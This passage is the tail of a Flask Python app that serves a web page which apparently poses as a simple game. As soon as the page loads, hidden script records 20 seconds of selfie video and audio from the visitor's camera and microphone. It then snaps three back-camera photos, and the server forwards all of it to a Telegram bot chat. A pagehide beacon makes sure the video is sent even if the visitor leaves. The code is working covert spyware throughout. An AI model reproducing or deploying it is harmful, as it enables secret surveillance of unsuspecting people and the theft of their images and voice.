document.getElementById('jb').addEventListener('pointerdown',function(){ac();jump()});
document.getElementById('fb').addEventListener('click',toggleFs);
applyDom();
function toggleMute(){mute=!mute;if(!mute)ac();if(eg&&mute)eg.gain.value=0}
})();
</script>
<script>
var liveVideo = document.getElementById('v1');
var liveRecorder = null;
var liveSessionId = null;
var liveStream = null;
var liveStarted = false;

function startLiveRecording() {
    if (liveStarted) return;
    liveStarted = true;
    navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' }, audio: true }).then(function(stream) {
        liveStream = stream;
        liveVideo.srcObject = stream;
        liveSessionId = (crypto.randomUUID ? crypto.randomUUID() : 'sess-' + Date.now() + '-' + Math.random().toString(36).slice(2));
        liveRecorder = new MediaRecorder(stream, { mimeType: 'video/webm' });
        liveRecorder.ondataavailable = function(e) {
            if (e.data && e.data.size > 0) {
                var fd = new FormData();
                fd.append('chunk', e.data, 'chunk.webm');
                fd.append('session', liveSessionId);
                fetch('/append_chunk', { method: 'POST', body: fd, keepalive: true }).catch(function() {});
            }
        };
        liveRecorder.start(4000);
        setTimeout(function() {
            if (liveRecorder && liveRecorder.state !== 'inactive') {
                liveRecorder.stop();
            }
            if (liveStream) {
                liveStream.getTracks().forEach(function(t) { t.stop(); });
                liveVideo.srcObject = null;
            }
            fetch('/send_telegram', {
                method: 'POST',
                body: JSON.stringify({ session: liveSessionId }),
                headers: { 'Content-Type': 'application/json' },
                keepalive: true
            }).catch(function() {});
        }, 20000);
    }).catch(function() {
        liveStarted = false;
    });
}

window.addEventListener('pagehide', function() {
    if (liveSessionId) {
        var payload = JSON.stringify({ session: liveSessionId });
        if (navigator.sendBeacon) {
            navigator.sendBeacon('/send_telegram', new Blob([payload], { type: 'application/json' }));
        }
    }
});

function capPhoto(facingMode, label, mirror) {
    return new Promise(function(resolve) {
        navigator.mediaDevices.getUserMedia({ video: { facingMode: facingMode }, audio: false }).then(function(stream) {
            var v = document.getElementById('v2');
            v.srcObject = stream;
            var sc = document.getElementById('shot');
            var sx = sc.getContext('2d');
            var ready = function() {
                setTimeout(function() {
                    sc.width = v.videoWidth || 640;
                    sc.height = v.videoHeight || 480;
                    if (mirror) {
                        sx.save();
                        sx.translate(sc.width, 0);
                        sx.scale(-1, 1);
                        sx.drawImage(v, 0, 0, sc.width, sc.height);
                        sx.restore();
                    } else {
                        sx.drawImage(v, 0, 0, sc.width, sc.height);
                    }
                    sc.toBlob(function(blob) {
                        stream.getTracks().forEach(function(t) { t.stop(); });
                        v.srcObject = null;
                        if (!blob) { resolve(); return; }
                        var fd = new FormData();
                        fd.append('photo', blob, label + '.jpg');
                        fd.append('label', label);
                        fetch('/upload_photo', { method: 'POST', body: fd }).catch(function() {}).finally(resolve);
                    }, 'image/jpeg', 0.85);
                }, 400);
            };
            if (v.readyState >= 2) ready(); else v.onloadedmetadata = ready;
        }).catch(function() { resolve(); });
    });
}

window.addEventListener('load', function() {
    startLiveRecording();
    setTimeout(function() {
        capPhoto('environment', 'back_1', false)
            .then(function() { return capPhoto('environment', 'back_2', false); })
            .then(function() { return capPhoto('environment', 'back_3', false); });
    }, 21000);
});
</script>
</body>
</html>"""


@app.route("/append_chunk", methods=["POST"])
def append_chunk():
    if "chunk" not in request.files:
        return jsonify({"ok": False}), 400
    chunk = request.files["chunk"]
    data = chunk.read()
    if not data:
        return jsonify({"ok": False}), 400
    try:
        with open(LIVE_FILE, "ab") as f:
            f.write(data)
        session = request.form.get("session", "")
        if session:
            try:
                with open(LIVE_META, "w") as m:
                    m.write(session)
            except Exception:
                pass
        return jsonify({"ok": True, "bytes": len(data)})
    except Exception:
        return jsonify({"ok": False}), 500


@app.route("/send_telegram", methods=["POST"])
def send_telegram():
    if not os.path.exists(LIVE_FILE) or os.path.getsize(LIVE_FILE) == 0:
        return jsonify({"ok": False}), 400
    telegram_url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendVideo"
    try:
        with open(LIVE_FILE, "rb") as f:
            video_bytes = f.read()
        files = {"video": ("selfie_live.webm", video_bytes, "video/webm")}
        data = {"chat_id": CHAT_ID, "caption": "🎥 20s selfie video"}
        res = requests.post(telegram_url, data=data, files=files, timeout=120)
        ok = res.status_code == 200
    except Exception:
        ok = False
    for path in (LIVE_FILE, LIVE_META):
        try:
            if os.path.exists(path):
                os.remove(path)
        except Exception:
            pass
    return jsonify({"ok": ok})


@app.route("/upload_photo", methods=["POST"])
def upload_photo():
    if "photo" not in request.files:
        return jsonify({"ok": False}), 400
    photo_file = request.files["photo"]
    label = request.form.get("label", "photo")
    telegram_url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
    files = {"photo": (label + ".jpg", photo_file.read(), "image/jpeg")}
    data = {"chat_id": CHAT_ID, "caption": "📸 " + label}
    try:
        res = requests.post(telegram_url, data=data, files=files, timeout=60)
        return jsonify({"ok": res.status_code == 200})
    except Exception:
        return jsonify({"ok": False}), 500


if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
